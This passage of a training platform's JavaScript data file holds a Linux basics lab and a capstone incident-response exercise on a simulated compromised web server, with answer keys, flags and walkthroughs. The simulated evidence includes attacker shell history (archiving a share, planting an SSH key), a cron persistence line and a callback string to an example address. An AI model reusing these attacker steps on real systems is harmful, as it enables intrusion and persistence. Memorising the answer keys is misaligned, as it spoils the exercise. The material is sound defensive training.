0.0.0.0. What does that mean?",optionsHtml:["It is off","It accepts connections on every network address of the computer","Only local programs can reach it","It has no address"],explHtml:"If only this computer needs it then bind it to 127.0.0.1."}],groups:[{title:"Pack and unpack",checks:["tar","list","untar","gz"]},{title:"Install software",checks:["apt"]},{title:"Look at the network",checks:["ip","ss","dns","curl","wget"]},{title:"Work on another computer",checks:["ssh","scp"]}],walk:`<ol>
<li><code>tar -czf project.tar.gz project</code></li>
<li><code>tar -tzf project.tar.gz</code></li>
<li><code>mkdir restored</code>, <code>tar -xzf project.tar.gz -C restored</code></li>
<li><code>cp notes.txt n.txt</code>, <code>gzip n.txt</code>, <code>zcat n.txt.gz</code></li>
<li><code>sudo apt update</code>, <code>sudo apt install htop</code></li>
<li><code>ip a</code>: 10.20.4.17</li>
<li><code>ss -tlnp</code>: 8712</li>
<li><code>dig +short web01.harbourline.lab</code>: 10.20.4.20</li>
<li><code>curl http://api.harbourline.lab/v2/status</code>: east</li>
<li><code>wget http://intranet.harbourline.lab/tools/checklist.txt</code></li>
<li><code>ssh learner@backup01</code>, <code>ls /backups</code>, <code>exit</code></li>
<li><code>scp project.tar.gz learner@backup01:</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The one tar command everybody forgets, and how to remember it</li>
<li>Where software comes from on Linux</li>
<li>How to look at the network and move files over it</li>
</ul>
<h2 id="s-archives">Archives</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>tar -czf a.tar.gz folder</code></td>
<td><strong>C</strong>reate, g<strong>z</strong>ip, <strong>f</strong>ile</td>
</tr>
<tr>
<td><code>tar -tzf a.tar.gz</code></td>
<td>Lis<strong>t</strong></td>
</tr>
<tr>
<td><code>tar -xzf a.tar.gz -C dir</code></td>
<td>E<strong>x</strong>tract, into dir</td>
</tr>
<tr>
<td><code>gzip f</code>, <code>gunzip f.gz</code></td>
<td>Compress and unpack one file</td>
</tr>
<tr>
<td><code>zcat f.gz</code></td>
<td>Read a compressed file</td>
</tr>
<tr>
<td><code>zip -r a.zip folder</code>, <code>unzip a.zip</code></td>
<td>The format Windows users expect</td>
</tr>
</tbody></table></div>
<p><code>tar</code> puts many files into one. <code>gzip</code> makes one file smaller. <code>.tar.gz</code> is both.</p>
<p>List an unknown archive before you open it. A hostile one can hold paths like <code>../../etc/</code>, or thousands of files.</p>
<h2 id="s-packages">Packages</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>sudo apt update</code></td>
<td>Refresh the list of what exists</td>
</tr>
<tr>
<td><code>sudo apt upgrade</code></td>
<td>Install newer versions of what you have</td>
</tr>
<tr>
<td><code>sudo apt install x</code></td>
<td>Install</td>
</tr>
<tr>
<td><code>sudo apt remove x</code></td>
<td>Remove</td>
</tr>
<tr>
<td><code>apt search x</code>, <code>apt show x</code></td>
<td>Look for packages, read about one</td>
</tr>
<tr>
<td><code>dpkg -l</code>, <code>dpkg -S /path</code></td>
<td>List what is installed, find which package owns a file</td>
</tr>
</tbody></table></div>
<p>Packages are <strong>signed</strong>, so nobody can swap them on the way to you. A script from a random web page has no such protection.</p>
<h2 id="s-looking-at-the-network">Looking at the network</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Answers</th>
</tr>
</thead>
<tbody><tr>
<td><code>ip a</code></td>
<td>What are my addresses?</td>
</tr>
<tr>
<td><code>ip route</code></td>
<td>Where do packets go?</td>
</tr>
<tr>
<td><code>ping -c 3 host</code></td>
<td>Does it answer?</td>
</tr>
<tr>
<td><code>traceroute host</code></td>
<td>Which way do packets take?</td>
</tr>
<tr>
<td><code>dig +short name</code>, <code>host name</code></td>
<td>Which address does this name have?</td>
</tr>
<tr>
<td><code>ss -tuln</code></td>
<td>What is listening here? <code>-p</code> shows the program</td>
</tr>
</tbody></table></div>
<h2 id="s-moving-data">Moving data</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>curl url</code></td>
<td>Prints it. <code>-O</code> saves, <code>-I</code> only headers, <code>-L</code> follows redirects</td>
</tr>
<tr>
<td><code>wget url</code></td>
<td>Downloads a file</td>
</tr>
<tr>
<td><code>ssh user@host</code></td>
<td>A shell on another computer, encrypted</td>
</tr>
<tr>
<td><code>ssh user@host cmd</code></td>
<td>Runs one command there</td>
</tr>
<tr>
<td><code>scp f user@host:</code></td>
<td>Copies a file there</td>
</tr>
<tr>
<td><code>scp user@host:f .</code></td>
<td>Copies a file here</td>
</tr>
</tbody></table></div>
<p>Everything after the colon in <code>scp</code> is a path on the other computer.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.openssh.com/manual.html" target="_blank" rel="noopener noreferrer">OpenSSH manual pages</a></li>
<li><a href="https://attack.mitre.org/techniques/T1021/004/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1021.004: SSH</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"tar",title:"You did not blow up",story:"You made an archive without looking up the options. According to a famous comic, that would have saved the world.",clue:"Pack an archive from memory.",when:"tar-made",link:["Ten seconds left","https://xkcd.com/1168/"],clueHtml:"Pack an archive from memory."},{id:"teapot",title:"I'm a teapot",story:"You asked a teapot for coffee, and it refused with status 418. That code began as an April Fools joke in 1998. When someone wanted to remove it from the software years later, so many people protested that it stayed.",clue:"There is a machine called `coffee` on this network. Ask it nicely with `curl`.",when:"tried(/^(curl|wget)\\b.*coffee/)",link:["The coffee pot protocol","https://en.wikipedia.org/wiki/Hyper_Text_Coffee_Pot_Control_Protocol"],clueHtml:"There is a machine called <code>coffee</code> on this network. Ask it nicely with <code>curl</code>."}]},{schema_version:1,id:"13-the-break-in",title:"Case file: the break-in on web01",summary:"Somebody got into the web server last night. Follow the trail, throw them out and write the report.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["incident-response","log-analysis","web-shell","persistence","capstone"],objectives:["Build a timeline from logs","Find and remove persistence","Report findings with evidence"],standards:{mitre_attack:["T1110.001","T1078","T1505.003","T1053.003","T1098.004","T1560.001","T1041"],nist:["SP 800-61r3","SP 800-86"]},lesson:"lesson.md",desktop:{machine:"linux",world:{host:"web01",ip:"10.20.4.20",compromised:!0},apps:["terminal","report","files","editor","guide"],open:["terminal"],banner:!1,notify:{title:"Ticket 2304: strange traffic from web01",body:"From Priya: web01 sent 4.8 MB to an address we do not know at 02:26. Nobody was working. Your turn.",icon:"report"},files:[{path:"/srv/www/site/index.html",owner:"deploy",group:"www-data",content:`<h1>Harbourline Logistics</h1>
`,age:20},{path:"/srv/www/site/upload.php",owner:"deploy",group:"www-data",content:`<?php /* photo upload form. Accepts any file type. TODO: check the type */ ?>
`,age:20},{path:"/srv/www/site/uploads/berth4.jpg",owner:"www-data",binary:!0,content:"ÿØÿà\0JFIF\0%NOISE4%",age:9},{path:"/srv/www/site/uploads/.thumbs.php",owner:"www-data",content:`<?php /* Simulated web shell. The real thing runs whatever command arrives in a hidden field.
   The working code is left out on purpose. */ ?>
`,age:.29},{path:"/srv/www/site/uploads/export.tar.gz",owner:"www-data",binary:!0,content:"\b\0%NOISE7%%NOISE8%",age:.285},{path:"/home/deploy/.ssh",dir:!0,owner:"deploy",mode:"700",age:.3},{path:"/home/deploy/.ssh/authorized_keys",owner:"deploy",mode:"600",content:`ssh-ed25519 AAAAC3NzaSIMULATEDkeyForTheBuildServer deploy@build01
ssh-ed25519 AAAAC3NzaSIMULATEDkeyThatNobodyKnows nobody@nowhere
`,age:.295},{path:"/home/deploy/.bash_history",owner:"deploy",mode:"600",content:`id
uname -a
ls -la /srv/www/site
cat /etc/passwd
tar -czf /srv/www/site/uploads/export.tar.gz /srv/share
echo 'ssh-ed25519 AAAA... nobody@nowhere' >> ~/.ssh/authorized_keys
mkdir /tmp/.x
exit
`,age:.284},{path:"/etc/cron.d/logcheck",owner:"root",content:`# check logs every five minutes
*/5 * * * * deploy /tmp/.x/kworker >/dev/null 2>&1
`,age:.29},{path:"/tmp/.x/kworker",owner:"deploy",mode:"755",binary:!0,content:"ELF\0\0\0\0\0%NOISE9%\0connect\x00198.51.100.201:4444\0SHELLSCHOOL{not_a_kernel_thread}\0%NOISE10%",age:.29}],procs:[{pid:40188,user:"deploy",name:"kworker",cmd:"/tmp/.x/kworker",cpu:3.1,mem:.4,rss:16800,vsz:71200,start:"02:25",time:"0:31"}],conns:[{proto:"tcp",local:"10.20.4.20:51812",peer:"198.51.100.201:4444",name:"kworker",pid:40188}]},report:{title:"Incident report, ticket 2304",intro:"Answer from the evidence on web01. Times are in UTC.",fields:[{label:"Address of the attacker",accept:["198.51.100.201"],wrong:"Many addresses fail. Only one gets in with a password."},{label:"Account they logged in with",accept:["deploy"],wrong:"Search auth.log for Accepted password."},{label:"How many failed passwords came from that address between 02:00 and 03:00",accept:["38"],wrong:"grep the address and Failed password, then only lines that start with Nov 18 02."},{label:"Name of the web shell",help:"The file that took commands through the website.",accept:[".thumbs.php","thumbs.php","/thumbs\\.php$/"],wrong:"Look at what the address requested in the web log."},{label:"File they downloaded with the data",accept:["export.tar.gz","/export\\.tar\\.gz$/"],wrong:"The last request from that address in the web log."},{label:"Folder that was in it",help:"The attacker's shell history shows the command.",accept:["/srv/share","srv/share"],wrong:"Read /home/deploy/.bash_history with sudo."},{label:"How the hidden program restarts",options:["A line in .bashrc","A cron job called logcheck","A systemd service","It does not"],accept:["A cron job called logcheck"],wrong:"Look for new files under /etc."},{label:"How they could log in again without a password",options:["A new user","An SSH key in authorized_keys","A weak root password","They could not"],accept:["An SSH key in authorized_keys"],wrong:"Look in the .ssh folder of the account."},{label:"What would have stopped the first step",options:["A faster CPU","Keys only or limits on login attempts","A longer host name","More disk space"],accept:["Keys only or limits on login attempts"],wrong:"They guessed a password by trying many."}],success:"Your report has a timeline, evidence and a fix. That is what separates a hunch from an investigation.",flag:"SHELLSCHOOL{case_closed_web01}"},checks:[{id:"ev",title:"Before anything else, copy `auth.log` and the nginx `access.log` into a folder `evidence` in your home",detail:"Then make checksums of the copies with `sha256sum`.",type:"simulated_state",condition:"exists(/home/learner/evidence/auth.log) && exists(/home/learner/evidence/access.log) && ran(sha256sum)",see:{t:"A plan",id:"s-a-plan"},near:[{k:"if",cond:"exists(/home/learner/evidence/auth.log) && !exists(/home/learner/evidence/access.log)",html:"One of two. The web log is in /var/log/nginx."},{k:"if",cond:"exists(/home/learner/evidence/auth.log) && exists(/home/learner/evidence/access.log)",html:"Both are copied. Now run <code>sha256sum evidence/*</code>."}],hints:["Make a folder first. Both logs are under /var/log.","auth.log is directly in /var/log, and access.log is in /var/log/nginx. Copy both with one <code>cp</code>.","<code>mkdir evidence</code>, <code>cp /var/log/auth.log /var/log/nginx/access.log evidence/</code>, <code>sha256sum evidence/*</code>"],learnHtml:"Everything you do on a hacked computer changes it. So copy the logs first and take a fingerprint of each copy. Then you can prove later that nobody edited them.",answer:{cmds:["mkdir evidence","cp /var/log/auth.log /var/log/nginx/access.log evidence/","sha256sum evidence/*"]},titleHtml:"Before anything else, copy <code>auth.log</code> and the nginx <code>access.log</code> into a folder <code>evidence</code> in your home",detailHtml:"Then make checksums of the copies with <code>sha256sum</code>."},{id:"in",title:"Find the successful password login. At what time was it?",detail:"Hours and minutes are enough.",type:"answer_submitted",prompt:"Time, like 14:05",accept:["02:02","/^0?2:02(:\\d\\d)?( utc)?$/"],see:{t:"Brute force",id:"s-brute-force"},near:[{k:"cmd",re:"^grep .*Accepted (?!password)",fl:"",html:"Most of these are staff with their keys. Look only for &quot;Accepted password&quot;."},{k:"ans",v:"09:14",html:"That is the time now. Search auth.log for &quot;Accepted password&quot;."}],hints:["Failures say &quot;Failed password&quot;. What would a success say?","It says &quot;Accepted&quot;. Staff log in with &quot;publickey&quot;, so look for &quot;Accepted password&quot;.","<code>grep &#39;Accepted password&#39; /var/log/auth.log</code>. It is deploy from 198.51.100.201, at <strong>02:02</strong>."],learnHtml:"Hundreds of failed logins are normal on the internet. What matters is the one that <strong>worked</strong>. Staff here use keys, so a login with a password stands out.",answer:{v:"02:02"},titleHtml:"Find the successful password login. At what time was it?",detailHtml:"Hours and minutes are enough."},{id:"web",title:"See everything that address did on the website",detail:"Search the web log for the attacker's address.",type:"simulated_state",condition:"typed(/198\\.51\\.100\\.201.*access\\.log/)",see:{t:"Web shells",id:"s-web-shells"},near:[{k:"cmd",re:"^grep .*Failed",fl:"",html:"Many addresses fail. Take the one that got in, and search the web log for it."}],hints:["You have the address. Search the web log for it.","The web log is /var/log/nginx/access.log, or your copy in evidence. Read the requests from top to bottom, like a story.","<code>grep 198.51.100.201 /var/log/nginx/access.log</code>. They uploaded something, used .thumbs.php, and downloaded export.tar.gz."],learnHtml:"One address links the two logs. You found it in the login log. Now see what the same visitor did on the website.",answer:{cmds:["grep 198.51.100.201 /var/log/nginx/access.log"]},titleHtml:"See everything that address did on the website",detailHtml:"Search the web log for the attacker&#39;s address."},{id:"proc",title:"A process pretends to be part of the kernel. What is its process ID?",type:"answer_submitted",prompt:"PID",accept:["40188"],see:{t:"Where attackers hide on Linux",id:"s-where-attackers-hide-on-linux"},near:[{k:"cmd",re:"^ps aux$",fl:"",html:"It is a long list. Look at who owns each process. Kernel threads always belong to root."},{k:"ans",v:"84",html:"That one is genuine: square brackets, owned by root, no file."}],hints:["List all processes, and look for a name that sounds like the kernel but has a path.","Kernel threads look like <code>[kswapd0]</code> and belong to root. Look at the processes that belong to deploy.","<code>ps aux | grep kworker</code> shows /tmp/.x/kworker with PID <strong>40188</strong>. No kernel thread lives in /tmp."],learnHtml:"Attackers give programs boring names. Real kernel threads appear in square brackets, like <code>[kswapd0]</code>. One entry has a similar name but shows a path to a file.",answer:{v:"40188"},titleHtml:"A process pretends to be part of the kernel. What is its process ID?"},{id:"flag",title:"Look inside that program without running it",type:"flag_submitted",flag_id:"flag-1",see:{t:"Where attackers hide on Linux",id:"s-where-attackers-hide-on-linux"},near:[{k:"cmd",re:"^\\/tmp\\/\\.x\\/kworker",fl:"",html:"Never run the suspect. Use <code>strings</code> on it."}],hints:["Which command shows the readable text in a program? You used it in lab 4.","The path is in the process list: /tmp/.x/kworker.","<code>strings /tmp/.x/kworker</code>. Look for SHELLSCHOOL. Above it is the attacker&#39;s server and port."],learnHtml:"You know the path from the process list. Do not run it. You have a tool that prints the readable text inside a program.",answer:{v:"SHELLSCHOOL{not_a_kernel_thread}"},titleHtml:"Look inside that program without running it"},{id:"kill",title:"Stop it, and remove the job that starts it again",detail:"Use `sudo`. The password is shellschool.",type:"simulated_state",condition:"noproc(kworker) && gone(/etc/cron.d/logcheck)",see:{t:"Where attackers hide on Linux",id:"s-where-attackers-hide-on-linux"},near:[{k:"if",cond:"noproc(kworker)",html:"It has stopped for now. Find out what would start it again: <code>sudo find /etc -type f -mtime -1</code>."},{k:"if",cond:"gone(/etc/cron.d/logcheck)",html:"The scheduled job is gone. The program itself is still running."},{k:"cmd",re:"^kill ",fl:"",html:"It belongs to deploy, so you need <code>sudo</code>."}],hints:["There are two jobs: stop the program, and find what starts it.","Scheduled jobs are in /etc/cron.d. <code>sudo find /etc -type f -mtime -1</code> shows which file is new.","<code>sudo kill 40188</code>, then <code>sudo rm /etc/cron.d/logcheck</code>. The password is <code>shellschool</code>."],learnHtml:"If you only stop the program, it comes back. Something starts it again every few minutes. Look for files in <code>/etc</code> that changed last night.",answer:{cmds:["sudo kill 40188","sudo rm /etc/cron.d/logcheck"]},titleHtml:"Stop it, and remove the job that starts it again",detailHtml:"Use <code>sudo</code>. The password is shellschool."},{id:"shell",title:"Remove the web shell and the hidden program",type:"simulated_state",condition:"gone(/srv/www/site/uploads/.thumbs.php) && gone(/tmp/.x/kworker)",see:{t:"Web shells",id:"s-web-shells"},near:[{k:"if",cond:"gone(/tmp/.x/kworker)",html:"The program is gone. The web shell is still in the uploads folder."},{k:"if",cond:"gone(/srv/www/site/uploads/.thumbs.php)",html:"The web shell is gone. The hidden program is still in /tmp/.x."}],hints:["You know both paths already: one from the web log, one from the process list.","The website is in /srv/www/site, and uploads go to the folder uploads. <code>ls -la</code> shows the hidden file.","<code>sudo rm /srv/www/site/uploads/.thumbs.php /tmp/.x/kworker</code>"],learnHtml:"The web shell lets them run commands through the website, and the hidden program calls them back. Both have to go. <code>ls -a</code> shows names that start with a dot.",answer:{cmds:["sudo rm /srv/www/site/uploads/.thumbs.php /tmp/.x/kworker"]},titleHtml:"Remove the web shell and the hidden program"},{id:"keys",title:"Remove the unknown key from the account, and leave the good one",type:"simulated_state",condition:"has(/home/deploy/.ssh/authorized_keys, /build01/) && !has(/home/deploy/.ssh/authorized_keys, /nowhere/)",see:{t:"Where attackers hide on Linux",id:"s-where-attackers-hide-on-linux"},near:[{k:"if",cond:"gone(/home/deploy/.ssh/authorized_keys)",html:"Now the build server cannot get in either. Press Reset if you want to try again, and remove only one line."},{k:"cmd",re:"^(cat|nano|vim|sed) .*authorized_keys",fl:"",html:"This file belongs to deploy, so you need <code>sudo</code>."}],hints:["Keys are in the home of the account, in the folder .ssh. Look at the file with <code>sudo cat</code>.","There are two lines. The comment at the end says who each key belongs to. Remove only the one you do not recognise.","<code>sudo sed -i &#39;/nowhere/d&#39; /home/deploy/.ssh/authorized_keys</code> deletes the line that contains &quot;nowhere&quot;. <code>sudo nano</code> works too."],learnHtml:"An SSH key in <code>authorized_keys</code> opens the account without a password, even after you change it. Compare the comment at the end of each line. One of them belongs to the build server and must stay.",answer:{cmds:["sudo sed -i '/nowhere/d' /home/deploy/.ssh/authorized_keys"]},titleHtml:"Remove the unknown key from the account, and leave the good one"},{id:"pw",title:"Give the account `deploy` a new password",detail:"Eight characters or more. `sudo passwd deploy`",type:"simulated_state",condition:"passwd-set",see:{t:"Brute force",id:"s-brute-force"},near:[{k:"cmd",re:"^passwd",fl:"",html:"That would change your own password. Use <code>sudo passwd deploy</code>."}],hints:["It is the command for passwords, with the name of the account behind it.","You are changing somebody else&#39;s password, so you need <code>sudo</code>.","<code>sudo passwd deploy</code>, then type the new password twice. Eight characters or more."],learnHtml:"They guessed the old password, so they know it. A long one made of random words is hard to guess. The best fix is to allow only keys.",answer:{cmds:["sudo passwd deploy"]},titleHtml:"Give the account <code>deploy</code> a new password",detailHtml:"Eight characters or more. <code>sudo passwd deploy</code>"},{id:"rep",title:"Submit the incident report",type:"simulated_state",condition:"report.ok",see:{t:"A plan",id:"s-a-plan"},near:[],hints:["Open <strong>Incident Report</strong> in the dock. Every wrong field tells you where to look.","To count the failed attempts: <code>grep 198.51.100.201 /var/log/auth.log | grep &#39;Nov 18 02&#39; | grep -c Failed</code>. To see what they packed: <code>sudo cat /home/deploy/.bash_history</code>.","198.51.100.201, deploy, 38, .thumbs.php, export.tar.gz, /srv/share, a cron job called logcheck, an SSH key in authorized_keys, keys only or limits on login attempts."],learnHtml:"Write what happened, how you know, and what to change. Somebody who was not there should be able to follow it.",answer:{steps:["198.51.100.201, deploy, 38, .thumbs.php, export.tar.gz, /srv/share, a cron job called logcheck, an SSH key in authorized_keys, keys only or limits on login attempts."]},titleHtml:"Submit the incident report"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{not_a_kernel_thread}",points:100,awarded_for:"Unmasking a disguised process"}],quiz:[{id:"q1",prompt:"Why copy the logs before you clean up?",options:["To save space","Copies are easier to read","It is faster","Cleaning changes the system, and the attacker may still be able to delete the originals"],correct:3,explanation:"Evidence first. The checksum shows later that nobody changed your copy.",promptHtml:"Why copy the logs before you clean up?",optionsHtml:["To save space","Copies are easier to read","It is faster","Cleaning changes the system, and the attacker may still be able to delete the originals"],explHtml:"Evidence first. The checksum shows later that nobody changed your copy."},{id:"q2",prompt:"You killed the process and changed the password. Are you done?",options:["Yes","Only if the logs are empty","Only if you restart","No, the SSH key and the cron job still let them back in"],correct:3,explanation:"Attackers leave several ways back. Find all of them before you close any of them loudly.",promptHtml:"You killed the process and changed the password. Are you done?",optionsHtml:["Yes","Only if the logs are empty","Only if you restart","No, the SSH key and the cron job still let them back in"],explHtml:"Attackers leave several ways back. Find all of them before you close any of them loudly."},{id:"q3",prompt:"Would you trust web01 again after this lab?",options:["After a restart","On a real case you would rebuild it from a clean image, because you cannot prove you found everything","Only on weekdays","Yes fully"],correct:1,explanation:"Cleaning is a good exercise. Rebuilding is good practice.",promptHtml:"Would you trust web01 again after this lab?",optionsHtml:["After a restart","On a real case you would rebuild it from a clean image, because you cannot prove you found everything","Only on weekdays","Yes fully"],explHtml:"Cleaning is a good exercise. Rebuilding is good practice."},{id:"q4",prompt:"What was the root mistake that let the web shell in?",options:["The photo was too big","The server was too fast","The logs were too long","The site accepted any file type and ran it"],correct:3,explanation:"Check uploads and store them where nothing is executed.",promptHtml:"What was the root mistake that let the web shell in?",optionsHtml:["The photo was too big","The server was too fast","The logs were too long","The site accepted any file type and ran it"],explHtml:"Check uploads and store them where nothing is executed."}],groups:[{title:"Save the evidence",checks:["ev"]},{title:"Follow the trail",checks:["in","web","proc","flag"]},{title:"Throw them out",checks:["kill","shell","keys","pw"]},{title:"Report it",checks:["rep"]}],walk:`<ol>
<li><code>mkdir evidence</code>, <code>cp /var/log/auth.log /var/log/nginx/access.log evidence/</code>, <code>cd evidence</code>, <code>sha256sum *</code></li>
<li><code>grep &#39;Accepted password&#39; auth.log</code>: deploy, from 198.51.100.201.</li>
<li><code>grep 198.51.100.201 auth.log | grep &#39;Nov 18 02&#39; | grep -c Failed</code>: 38</li>
<li><code>grep 198.51.100.201 access.log</code>: upload.php, then .thumbs.php, then export.tar.gz.</li>
<li><code>sudo cat /home/deploy/.bash_history</code>: they packed /srv/share.</li>
<li><code>ps aux | grep kworker</code>: 40188, from /tmp/.x. Then <code>strings /tmp/.x/kworker</code></li>
<li><code>sudo find /etc -type f -mtime -1</code>: /etc/cron.d/logcheck</li>
<li><code>sudo kill 40188</code>, then <code>sudo rm /etc/cron.d/logcheck /tmp/.x/kworker /srv/www/site/uploads/.thumbs.php</code></li>
<li><code>sudo sed -i &#39;/nowhere/d&#39; /home/deploy/.ssh/authorized_keys</code></li>
<li><code>sudo passwd deploy</code></li>
<li>Open Incident Report and fill it in.</li>
</ol>
`,lessonHtml:`<h2 id="s-the-situation">The situation</h2>
<p>At 02:26 UTC, web01 sent 4.8 MB to an address nobody knows. The night shift was asleep. The website still works, and that is what worries Priya.</p>
<p>This is the final lab of Linux 101. It uses almost everything you have learned, and it is close to how a real first look at a hacked server goes.</p>
<h2 id="s-a-plan">A plan</h2>
<ol>
<li><strong>Preserve.</strong> Copy the logs and make checksums. From now on, work on the copies.</li>
<li><strong>Find the way in.</strong> Who logged in, from where, and how?</li>
<li><strong>Follow them.</strong> What did that address do next?</li>
<li><strong>Find what stayed.</strong> Processes, scheduled jobs, keys, new files.</li>
<li><strong>Remove it all at once.</strong> Half a clean-up tells the attacker you are awake.</li>
<li><strong>Report.</strong> What happened, how you know, what to fix.</li>
</ol>
<h2 id="s-where-attackers-hide-on-linux">Where attackers hide on Linux</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>Look with</th>
</tr>
</thead>
<tbody><tr>
<td>Scheduled jobs</td>
<td><code>ls -la /etc/cron*</code>, <code>crontab -l</code></td>
</tr>
<tr>
<td>SSH keys</td>
<td><code>~/.ssh/authorized_keys</code> of every user</td>
</tr>
<tr>
<td>Shell settings</td>
<td><code>.bashrc</code>, <code>.profile</code></td>
</tr>
<tr>
<td>Temporary folders</td>
<td><code>ls -la /tmp /var/tmp /dev/shm</code></td>
</tr>
<tr>
<td>Web folders</td>
<td>New <code>.php</code> files, names with a dot</td>
</tr>
<tr>
<td>Processes</td>
<td><code>ps aux</code>, <code>pstree</code>, <code>ss -tnp</code></td>
</tr>
<tr>
<td>Services</td>
<td><code>/etc/systemd/system</code></td>
</tr>
</tbody></table></div>
<p><code>find /etc /srv /home /tmp -type f -mtime -1</code> lists what changed in the last day. It is often the best question you can ask.</p>
<h2 id="s-brute-force">Brute force</h2>
<p>Guessing passwords by trying many is called <strong>brute force</strong>. In the log it is a long row of <code>Failed password</code>, very close together. Look for the one line where it stops failing.</p>
<p>Stop it with SSH keys only (<code>PasswordAuthentication no</code>), limits on attempts, and long passwords.</p>
<h2 id="s-web-shells">Web shells</h2>
<p>A <strong>web shell</strong> is a small script an attacker puts on a website. Visit the page, and it runs commands on the server. It got here through an upload form that accepts any file.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86: Integrating Forensic Techniques into Incident Response</a></li>
<li><a href="https://attack.mitre.org/techniques/T1505/003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1505.003: Web Shell</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"cuckoo",title:"The cuckoo's egg",story:"You read the intruder's own history. In 1986 Clifford Stoll looked into 75 cents of missing computer time. It led him to a hacker who was selling secrets to the KGB, and he caught him by quietly reading along.",clue:"Read what the intruder typed.",when:"tried(/bash_history/)",link:["Read about the hunt","https://en.wikipedia.org/wiki/The_Cuckoo's_Egg_(book)"],clueHtml:"Read what the intruder typed."},{id:"hackback",title:"Do not hack back",story:"You tried to reach the attacker. In real life that can warn them, hit an innocent person whose computer was taken over, and break the law. This address is safe: like 555 phone numbers in films, it is reserved for examples.",clue:"Knock on the attacker's door.",when:"tried(/^(sudo )?(ping|curl|wget|nc|nmap|ssh|telnet|whois|dig|traceroute)\\b.*(198\\.51\\.100|203\\.0\\.113)/)",link:["Addresses for examples","https://en.wikipedia.org/wiki/Reserved_IP_addresses"],clueHtml:"Knock on the attacker&#39;s door."}]}]};export{o as default};
